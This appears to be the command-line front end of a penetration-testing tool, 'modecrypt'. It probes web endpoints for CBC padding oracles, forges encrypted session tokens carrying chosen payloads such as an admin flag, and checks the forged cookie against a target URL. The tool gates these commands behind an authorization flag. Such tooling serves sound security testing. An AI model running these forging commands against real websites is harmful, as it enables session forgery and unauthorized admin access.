import argparse
import base64
import binascii
import json
import sys
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import urlsplit
from urllib.request import Request, urlopen

from modecrypt.attacks.base import AttackResult
from modecrypt.attacks.cbc.http_oracle import (
    HttpOracleConfig,
    HttpPaddingOracle,
    OracleRequestError,
)
from modecrypt.attacks.cbc.oracle_detector import detect_padding_oracle
from modecrypt.attacks.cbc.padding_oracle import PaddingOracleAttack
from modecrypt.attacks.ecb import cli as ecb_cli
from modecrypt.core.assessment import assess

ITEMS = {"session-token": "Session token"}
TOKEN_ENCODINGS = ("base64", "base64url", "hex", "raw")
CBC_TOKEN_ENCODING = "base64"


def website_url(value: str) -> str:
    if any(character.isspace() or ord(character) < 32 for character in value):
        raise argparse.ArgumentTypeError(
            "website URL must not contain whitespace or control characters"
        )

    try:
        parsed = urlsplit(value)
        port = parsed.port
    except ValueError as error:
        raise argparse.ArgumentTypeError("invalid website URL") from error

    if parsed.scheme not in {"http", "https"} or not parsed.hostname or port == 0:
        raise argparse.ArgumentTypeError("enter a website URL beginning with http:// or https://")
    if parsed.username is not None or parsed.password is not None:
        raise argparse.ArgumentTypeError("website URL must not contain credentials")
    return value


def read_evidence(path: Path) -> dict[str, object]:
    evidence = json.loads(path.read_text(encoding="utf-8"))
    if not isinstance(evidence, dict):
        raise TypeError("the evidence file must contain a JSON object")
    return evidence


def decode_token(value: str, encoding: str) -> bytes:
    """Decode the token copied from the target into the bytes sent on the wire."""
    value = value.strip()
    try:
        if encoding == "base64":
            return base64.b64decode(value, validate=True)
        if encoding == "base64url":
            padded = value + "=" * (-len(value) % 4)
            return base64.urlsafe_b64decode(padded)
        if encoding == "hex":
            return bytes.fromhex(value)
        return value.encode("latin-1")
    except (ValueError, binascii.Error) as error:
        raise ValueError(f"token is not valid {encoding}") from error


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(prog="modecrypt")
    commands = parser.add_subparsers(required=True, dest="command")

    assess_parser = commands.add_parser("assess", help="review session-token evidence")
    assess_parser.add_argument("website", type=website_url)
    assess_parser.add_argument("--item", choices=ITEMS, default="session-token")
    assess_parser.add_argument("--evidence", type=Path, help="path to a local JSON evidence file")

    cbc_parser = commands.add_parser("cbc", help="CBC-mode checks for authorized targets")
    cbc_commands = cbc_parser.add_subparsers(required=True, dest="cbc_command")
    probe_parser = cbc_commands.add_parser(
        "probe",
        help="check whether an endpoint leaks distinguishable padding errors",
    )
    probe_parser.add_argument("config", type=Path, help="path to the oracle JSON config")
    token_source = probe_parser.add_mutually_exclusive_group(required=True)
    token_source.add_argument("--token", help="token copied from the target")
    token_source.add_argument(
        "--token-file",
        type=Path,
        help="read the token from a file instead of the command line",
    )
    probe_parser.add_argument(
        "--token-encoding",
        choices=TOKEN_ENCODINGS,
        default=CBC_TOKEN_ENCODING,
        help="encoding used by the copied token",
    )
    probe_parser.add_argument("--attempts", type=int, default=3)
    probe_parser.add_argument("--item", choices=ITEMS, default="session-token")
    probe_parser.add_argument("--website", help="website label for the report")
    probe_parser.add_argument(
        "--authorized",
        action="store_true",
        help="confirm you have permission to test the configured endpoint",
    )

    forge_parser = cbc_commands.add_parser(
        "forge",
        help="encrypt a chosen payload with CBC-R and optionally verify it",
    )
    forge_parser.add_argument("config", type=Path, help="path to the oracle JSON config")
    payload_source = forge_parser.add_mutually_exclusive_group(required=True)
    payload_source.add_argument(
        "--payload",
        help='plaintext to encrypt, for example \'{"admin":1}\'',
    )
    payload_source.add_argument(
        "--payload-file",
        type=Path,
        help="read the plaintext payload from a file",
    )
    forge_parser.add_argument("--workers", type=int, default=16)
    forge_parser.add_argument("--objective", default="Gain admin-only access")
    forge_parser.add_argument("--item", choices=ITEMS, default="session-token")
    forge_parser.add_argument("--website", help="website label for the report")
    forge_parser.add_argument(
        "--verify-url",
        help="URL to request with the forged token in a cookie",
    )
    forge_parser.add_argument(
        "--cookie-name",
        default="vault_session",
        help="cookie name used with --verify-url",
    )
    forge_parser.add_argument("--verify-status", type=int, default=200)
    forge_parser.add_argument(
        "--verify-marker",
        help="text that must appear in the verify response",
    )
    forge_parser.add_argument("--report", type=Path, help="write a JSON report file")
    forge_parser.add_argument(
        "--authorized",
        action="store_true",
        help="confirm you have permission to test the configured endpoint",
    )

    attack_parser = commands.add_parser(
        "attack", help="run an attack: attack <mode> <technique>"
    )
    attack_modes = attack_parser.add_subparsers(dest="mode", metavar="<mode>")
    ecb_cli.add_ecb_commands(attack_modes)
    attack_parser.set_defaults(_node_help=attack_parser.print_help)
    ecb_cli.add_ecb_commands(commands)

    raw = list(sys.argv[1:] if argv is None else argv)
    args = parser.parse_args(ecb_cli.normalize_argv(raw))

    if args.command in {"attack", "ecb"}:
        return ecb_cli.dispatch(parser, args)

    if args.command == "assess":
        return _run_assess(assess_parser, args)

    if args.cbc_command == "probe":
        if not args.authorized:
            probe_parser.error(
                "--authorized is required; only test endpoints you own or have written permission to assess"
            )
        return _run_cbc_probe(probe_parser, args)

    if not args.authorized:
        forge_parser.error(
            "--authorized is required; only test endpoints you own or have written permission to assess"
        )
    return _run_cbc_forge(forge_parser, args)


def _run_assess(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    try:
        evidence = read_evidence(args.evidence) if args.evidence else {}
        result = assess(evidence)
    except (OSError, ValueError, TypeError) as error:
        parser.error(str(error))

    print(f"Website    {args.website}")
    print(f"Item       {ITEMS[args.item]}")
    print(f"Mode       {result.mode or 'Unknown'}")
    source = "Supplied evidence" if result.mode else "No mode supplied"
    print(f"Evidence   {source}")
    for finding in result.findings:
        print(f"{finding.status:<10} {finding.label}")
    print(f"Result     {result.status}")
    return 0


def _run_cbc_probe(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    try:
        config = HttpOracleConfig.from_json_file(args.config)
        token_text = (
            args.token
            if args.token is not None
            else args.token_file.read_text(encoding="utf-8")
        )
        token = decode_token(token_text, args.token_encoding)
        oracle = HttpPaddingOracle(config, authorized=args.authorized)
        detection = detect_padding_oracle(oracle.observe, token, attempts=args.attempts)
    except (OSError, ValueError, TypeError) as error:
        parser.error(str(error))
    except OracleRequestError as error:
        print(f"Error      {error}")
        return 1

    endpoint = urlsplit(config.url)
    website = args.website or f"{endpoint.scheme}://{endpoint.netloc}"
    print(f"Website    {website}")
    print(f"Item       {ITEMS[args.item]}")
    print("Mode       CBC")
    print("Objective  Detect distinguishable padding errors")
    print(f"Probes     {detection.probes}")
    print(f"Verdict    {detection.verdict}")
    for observation in detection.evidence:
        print(f"Evidence   {observation}")
    return 0


def _run_cbc_forge(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    try:
        config = HttpOracleConfig.from_json_file(args.config)
        payload_text = (
            args.payload
            if args.payload is not None
            else args.payload_file.read_text(encoding="utf-8").strip()
        )
        if not payload_text:
            raise ValueError("payload must not be empty")

        oracle = HttpPaddingOracle(config, authorized=args.authorized)
        attack = PaddingOracleAttack(oracle, workers=args.workers, delay=0.0)
        forged = attack.encrypt_token(payload_text.encode("utf-8"), pad=True)
        oracle_status, oracle_body = oracle.fetch(forged)
    except (OSError, ValueError, TypeError) as error:
        parser.error(str(error))
    except OracleRequestError as error:
        print(f"Error      {error}")
        return 1

    evidence = [
        f"forged {len(forged)}-byte token from a {len(payload_text)}-byte payload",
        f"oracle endpoint returned HTTP {oracle_status}",
    ]
    oracle_text = oracle_body.decode("utf-8", errors="replace")
    if oracle_text:
        evidence.append(f"oracle response: {oracle_text[:300]}")

    verify_status: int | None = None
    verified: bool | None = None
    if args.verify_url:
        try:
            verify_status, verify_body = _http_get_with_cookie(
                args.verify_url,
                args.cookie_name,
                forged.hex(),
                timeout=config.timeout,
            )
        except (OSError, ValueError) as error:
            parser.error(str(error))

        verify_text = verify_body.decode("utf-8", errors="replace")
        marker_ok = args.verify_marker is None or args.verify_marker in verify_text
        verified = verify_status == args.verify_status and marker_ok
        evidence.append(f"verify URL returned HTTP {verify_status}")
        evidence.append(f"verify marker {'found' if marker_ok else 'not found'}")
        if verify_text:
            evidence.append(f"verify response: {verify_text[:300]}")
    elif oracle_status == 200:
        verified = True
    elif oracle_status == 403:
        verified = False

    if verified is True:
        result_status = "SUCCESS"
    elif verified is False:
        result_status = "FAILED"
    else:
        result_status = "UNVERIFIED"

    result = AttackResult(
        mode="CBC",
        objective=args.objective,
        status=result_status,
        evidence=tuple(evidence),
    )

    endpoint = urlsplit(config.url)
    website = args.website or f"{endpoint.scheme}://{endpoint.netloc}"
    print(f"Website    {website}")
    print(f"Item       {ITEMS[args.item]}")
    print("Mode       CBC")
    print(f"Objective  {args.objective}")
    print(f"Payload    {payload_text}")
    print(f"Workers    {args.workers}")
    print(f"Probes     {attack.probes}")
    print(f"Oracle     HTTP {oracle_status}")
    print(f"Forged     {forged.hex()}")
    if verify_status is not None:
        print(f"Verify     HTTP {verify_status}")
    for observation in result.evidence:
        print(f"Evidence   {observation}")
    print(f"Result     {result.status}")

    if args.report:
        report = {
            "website": website,
            "item": ITEMS[args.item],
            "mode": "CBC",
            "objective": args.objective,
            "payload": payload_text,
            "forged_token": forged.hex(),
            "observed_evidence": list(result.evidence),
            "outcome": result.status,
        }
        try:
            args.report.parent.mkdir(parents=True, exist_ok=True)
            args.report.write_text(
                json.dumps(report, indent=2) + "\n",
                encoding="utf-8",
            )
        except OSError as error:
            parser.error(str(error))

    return 0 if result.status == "SUCCESS" else 1


def _http_get_with_cookie(
    url: str,
    cookie_name: str,
    token_hex: str,
    *,
    timeout: float,
) -> tuple[int, bytes]:
    request = Request(
        url,
        headers={
            "Cookie": f"{cookie_name}={token_hex}",
            "User-Agent": "ModeCrypt/0.1 (authorized assessment)",
        },
        method="GET",
    )
    try:
        with urlopen(request, timeout=timeout) as response:
            return response.status, response.read()
    except HTTPError as error:
        return error.code, error.read()
    except URLError as error:
        raise OSError(f"verify request failed: {error.reason}") from error
